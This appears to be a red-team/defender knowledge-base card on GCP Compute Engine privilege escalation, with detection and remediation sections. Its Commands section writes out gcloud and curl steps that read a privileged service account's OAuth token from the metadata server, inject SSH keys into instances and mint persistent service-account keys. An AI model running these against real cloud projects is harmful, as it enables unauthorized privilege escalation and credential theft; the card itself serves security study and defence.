---
id: CLOUD-GCP-COMPUTE-PRIVESC
title: "GCP Compute Engine Privilege Escalation (actAs & SSH Metadata)"
category: cloud
attack: ["T1078.004", "T1098.001", "T1552.005", "T1098.004"]
platforms: ["cloud", "linux"]
tags: ["gcp", "compute", "privesc", "service-account", "actas"]
tools: ["gcloud", "gcp-scanner", "gcploit"]
risk: high
---
# GCP Compute Engine Privilege Escalation (actAs & SSH Metadata)

> **ATT&CK:** T1078.004, T1098.001, T1552.005, T1098.004 · **Category:** Cloud · **Platforms:** cloud, linux · **OPSEC risk:** high

## Overview

In GCP the permission iam.serviceAccounts.actAs is the pivot for most Compute privilege escalation: a principal that can actAs a more-privileged service account and create compute resources can launch a VM bound to that SA with the cloud-platform scope, then read the SA's OAuth token from the metadata server and inherit its project permissions. A second common path uses compute.instances.setMetadata (or project-wide setCommonInstanceMetadata) to inject an SSH key and log in as any user on an existing instance, running as its attached service account.

## Commands

```bash
# Map bindings and find who can actAs which service accounts (iam.serviceAccountUser/actAs).
gcloud projects get-iam-policy <PROJECT_ID> --format=json
# Identify privileged service accounts worth impersonating.
gcloud iam service-accounts list --project <PROJECT_ID>
# Launch a VM running the privileged SA with full scope (needs compute.instances.create + iam.serviceAccounts.actAs).
gcloud compute instances create <VM_NAME> --project <PROJECT_ID> --zone <ZONE> --service-account <PRIVILEGED_SA_EMAIL> --scopes=https://www.googleapis.com/auth/cloud-platform
# From the new VM, pull the attached SA's OAuth access token from the metadata server.
curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'
# Inject an SSH key into an existing instance to log in as its SA (needs compute.instances.setMetadata).
gcloud compute instances add-metadata <VM_NAME> --zone <ZONE> --metadata ssh-keys="<USER>:$(cat <PUBKEY>.pub)"
# Mint a long-lived JSON key for an SA you can impersonate for persistence (needs iam.serviceAccountKeys.create).
gcloud iam service-accounts keys create key.json --iam-account <SA_EMAIL>
```

## Detection & OPSEC

Admin Activity audit logs (always on, non-configurable) capture compute.instances.insert, compute.instances.setMetadata and iam.serviceAccountKeys.create with the caller identity, making VM creation and key minting high-signal events. The metadata-server token fetch is local and not logged, but every subsequent API call made with the token appears in Admin Activity / Data Access logs attributed to the service account, so an SA suddenly performing new operations or being used from an unexpected VM stands out. Security Command Center Event Threat Detection flags anomalous IAM grants, service-account key creation and self-investigation. Creating a cloud-platform-scoped VM bound to an admin SA, or adding SSH keys to a box you do not own, are strong detections. High risk in a logged project.

## Remediation

Treat iam.serviceAccounts.actAs, compute.instances.setMetadata and iam.serviceAccountKeys.create as privileged: grant them narrowly and never bundle them with Editor/Owner. Enforce the Disable Service Account Key Creation org policy and prefer short-lived credentials / Workload Identity over JSON keys; attach dedicated least-privilege SAs (not the default Compute SA with Editor) and avoid the cloud-platform scope. Enable OS Login with IAM-controlled SSH and set block-project-ssh-keys=true. Export Admin Activity and Data Access logs, enable Security Command Center Premium / Event Threat Detection, and alert on SA key creation, VM creation with privileged SAs, and setMetadata on instances.

## References

- https://attack.mitre.org/techniques/T1078/004/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/index.html
- https://github.com/google/gcp_scanner

